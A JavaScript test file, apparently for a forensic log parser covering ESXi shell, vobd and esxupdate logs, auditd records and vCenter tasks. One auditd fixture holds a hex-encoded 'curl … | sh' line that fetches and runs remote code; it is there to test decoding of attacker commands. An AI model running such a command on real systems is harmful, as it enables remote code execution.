'use strict';
const test = require('node:test');
const assert = require('node:assert');
const { loadApp, plain } = require('./helpers/load-app');

const hex = (s) => Buffer.from(s, 'utf8').toString('hex').toUpperCase();

test('ESXi 7 and ESXi 8 line layouts are both read, and caps keep the newest entries', () => {
  const { c } = loadApp();
  const shell = ['2025-06-01T00:00:00.000Z In(14) shell[2100]: [root]: ls', '2025-06-01T00:00:00.000Z shell[2100]: [root]: ls'];
  const vobd = [], esxupdate = [];
  for (let i = 0; i < 4500; i++) {
    vobd.push(new Date(1.7e12 + i * 1000).toISOString() + (i % 2 ? ' In(14) vobd[2097]' : '') + ':  [UserLevelCorrelator] 12us: [esx.audit.ssh.enabled] SSH n' + i);
  }
  for (let i = 0; i < 70; i++) {
    const head = new Date(1.7e12 + i * 3600000).toISOString() + (i % 2 ? ' In(14) esxupdate[2]' : ' esxupdate');
    esxupdate.push(head + ': 1: HostImage: INFO: Adding VIB V' + i + ' to ImageProfile (Updated) P');
    esxupdate.push(head + ': 1: x: VIB W' + i + ' is being removed from ImageProfile P');
  }
  c.BTYPE = 'esxi';
  c.resolveLog = (r) => r[0];
  c.rotationsOf = () => [];
  c.logLinesRot = (r) => (/shell/.test(r) ? shell : /esxupdate/.test(r) ? esxupdate : []);
  c.logLines = (r) => (/vobd/.test(r) ? vobd : []);
  c.parseActions();

  assert.strictEqual(c.ACTIONS.filter((a) => a.src === 'shell.log').length, 2);
  const v = c.ACTIONS.filter((a) => a.src === 'vobd');
  assert.strictEqual(v.length, 4000);
  assert.match(v[0].cmd, /n500$/);
  assert.match(v[3999].cmd, /n4499/);
  assert.strictEqual(c.ESXUP_EVENTS.length, 60);
  assert.strictEqual(c.ESXUP_EVENTS[59].vibs.V69, 1);
  for (const log of [/vobd/, /esxupdate/]) assert.ok(c.LOG_TRUNC.some((x) => log.test(x)), 'cut not disclosed: ' + log);
});

test('the rotation limit keeps the newest files', () => {
  const { c, setMembers } = loadApp();
  setMembers(Array.from({ length: 16 }, (_, i) => 'var/run/log/hostd.' + i + '.gz'));
  const r = c.rotationsOf('var/run/log/hostd.log');
  assert.strictEqual(r.length, 12);
  assert.match(r[0], /\.11\.gz/);
  assert.match(r[11], /\.0\.gz/);
  assert.strictEqual(c.LOG_TRUNC.length, 1);
});

test('auditd: hex-encoded and split arguments are decoded', () => {
  const { c } = loadApp();
  c.auditRotations = () => ['audit.log'];
  c.logLines = () => [
    'type=EXECVE msg=audit(1750000000.1:5): argc=3 a0="bash" a1="-c" a2=' + hex('curl http://203.0.113.9/é|sh'),
    'type=EXECVE msg=audit(1750000001.1:6): argc=2 a0="echo" a1_len=8 a1[0]=' + hex('ab c') + ' a1[1]=' + hex(' def'),
    'type=EXECVE msg=audit(1750000002.1:7): argc=1 a0="id"',
  ];
  c.parseAuditd();
  assert.deepStrictEqual(plain(c.ACTIONS.map((a) => a.cmd)), ['bash -c curl http://203.0.113.9/é|sh', 'echo ab c def', 'id']);
});

test('auditd: the newest 2,000 commands are kept', () => {
  const { c } = loadApp();
  c.auditRotations = () => ['audit.log'];
  c.logLines = () => Array.from({ length: 2500 }, (_, i) => `type=EXECVE msg=audit(${1700000000 + i}.1:1): a0="constructor" a1="n${i}"`);
  c.parseAuditd();
  assert.strictEqual(c.ACTIONS.length, 2000);
  assert.match(c.ACTIONS[1999].cmd, /n2499/);
  assert.strictEqual(c.LOG_TRUNC.length, 1);
});

test('auditd: files are ordered oldest first, and a default run reads the live log', () => {
  const { c, setMembers } = loadApp();
  const names = () => plain(c.auditRotations().map(c.baseName));
  setMembers(['audit.log', 'audit.log.1', 'audit.log.2', 'audit.log.10', 'other'].map((n) => 'var/log/audit/' + n));
  assert.deepStrictEqual(names(), ['audit.log.10', 'audit.log.2', 'audit.log.1', 'audit.log']);
  setMembers(['audit.log-1700000000.gz', 'audit.log-1710000000.gz', 'audit.log'].map((n) => 'var/log/audit/' + n));
  assert.deepStrictEqual(names(), ['audit.log-1700000000.gz', 'audit.log-1710000000.gz', 'audit.log']);
  c.DEEPROT = false;
  assert.deepStrictEqual(plain(c.auditSelected().map(c.baseName)), ['audit.log-1710000000.gz', 'audit.log']);
});

test('appliance-management audit: the newest 4,000 rows are kept', () => {
  const { c } = loadApp();
  c.resolveLog = (r) => r[0];
  c.logLines = () => Array.from({ length: 4100 }, (_, i) => '2025-06-01T00:00:00.0Z: x Authorization request by user: root for service_id: com.vmware.appliance.logging, operation_id: set' + i);
  c.parseApplmgmtAudit();
  assert.strictEqual(c.ACTIONS.length, 4000);
  assert.match(c.ACTIONS[3999].cmd, /set4099/);
});

test('vCenter operations for the fleet chain: newest 1,500, with the method and not just the object id', () => {
  const { c } = loadApp();
  const log = Array.from({ length: 2000 }, (_, i) => `${new Date(1.75e12 + i * 1000).toISOString()} info vpxd[1] [Originator@6876 sub=vpxLro opID=op${i}] [VpxLRO] -- BEGIN task-${i} -- vm-${i} -- vim.VirtualMachine.powerOff -- s`);
  c.BTYPE = 'vcsa';
  c.vpxdLines = () => log;
  const ops = c.collectOpTasks();
  assert.strictEqual(Object.keys(ops).length, 1500);
  assert.ok(!ops.op0);
  assert.strictEqual(ops.op1999.method, 'vim.VirtualMachine.powerOff (vm-1999)');
});
